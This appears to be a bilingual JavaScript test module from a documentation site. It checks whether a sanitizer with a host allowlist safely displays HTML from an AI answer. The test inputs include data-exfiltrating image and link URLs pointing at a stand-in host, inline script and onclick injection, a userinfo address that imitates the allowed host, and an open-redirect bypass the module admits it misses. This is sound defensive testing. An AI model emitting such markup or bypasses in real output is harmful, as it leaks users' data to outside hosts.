/**
 * Essai figé — afficher la réponse d'une IA sans exécuter ce qu'elle contient.
 *
 * Figé : l'extrait a besoin d'un DOM et de DOMPurify, fournis ici par jsdom à la
 * construction du site. La zone n'injecte aucun HTML dans la page : elle montre
 * le HTML obtenu comme du texte. Les adresses vont vers des domaines réservés.
 */
import createDOMPurify from 'dompurify';
import { JSDOM } from 'jsdom';
import { safeHtml } from '../../snippets/display-an-ai-answer-without-running-it/n0.js';

const purify = createDOMPurify(new JSDOM('').window);

const T = {
  fr: {
    retire: (n) => (n > 1 ? `${n} adresses web retirées` : `${n} adresse web retirée`),
    rien: 'Aucune adresse web retirée',
  },
  en: {
    retire: (n) => (n > 1 ? `${n} web addresses removed` : `${n} web address removed`),
    rien: 'No web address removed',
  },
};

export default {
  level: 'N0',

  note: {
    fr: 'L’entrée est le HTML obtenu après le rendu de la réponse. Seul docs.example.com est autorisé. La sortie est montrée comme du texte.',
    en: 'The input is the HTML produced by rendering the answer. Only docs.example.com is allowed. The output is shown as text.',
  },

  run(input, lang) {
    const { html, removed_addresses: removed } = safeHtml(input, ['docs.example.com'], purify);
    return {
      output: html,
      verdict: { label: removed.length ? T[lang].retire(removed.length) : T[lang].rien, detail: removed.join(' ') },
    };
  },

  cases: [
    {
      label: { fr: 'Une réponse ordinaire avec un lien autorisé', en: 'An ordinary answer with an allowed link' },
      input: '<p>Voir <strong>le guide</strong> : <a href="https://docs.example.com/guide">ici</a>.</p>',
    },
    {
      label: { fr: 'Une image dont l’adresse emporte des données', en: 'An image whose address carries data out' },
      input: '<p><img src="https://collect.example/p.png?d=abc" alt="logo"></p>',
    },
    {
      label: { fr: 'Un lien vers un site inconnu', en: 'A link to an unknown site' },
      input: '<p><a href="https://collect.example/?d=abc">Lire la suite</a></p>',
    },
    {
      label: { fr: 'Un attribut qui lance du code', en: 'An attribute that runs code' },
      input: '<p onclick="x()">Bonjour</p><script>x()</script>',
    },
    {
      label: { fr: 'Une adresse qui imite l’hôte autorisé', en: 'An address imitating the allowed host' },
      input: '<a href="https://docs.example.com@collect.example/">docs</a>',
    },
    {
      label: { fr: 'Un hôte autorisé qui renvoie ailleurs', en: 'An allowed host that forwards elsewhere' },
      input: '<a href="https://docs.example.com/redirect?to=https://collect.example/">source</a>',
      fails: true,
      why: {
        fr: 'Le code juge l’hôte de l’adresse, pas ce que le serveur en fera. Si une page de votre hôte autorisé redirige vers l’adresse passée en paramètre, le lien sort.',
        en: 'The code judges the host of the address, not what the server will do with it. If a page on your allowed host redirects to the address given as a parameter, the link gets out.',
      },
    },
  ],
};
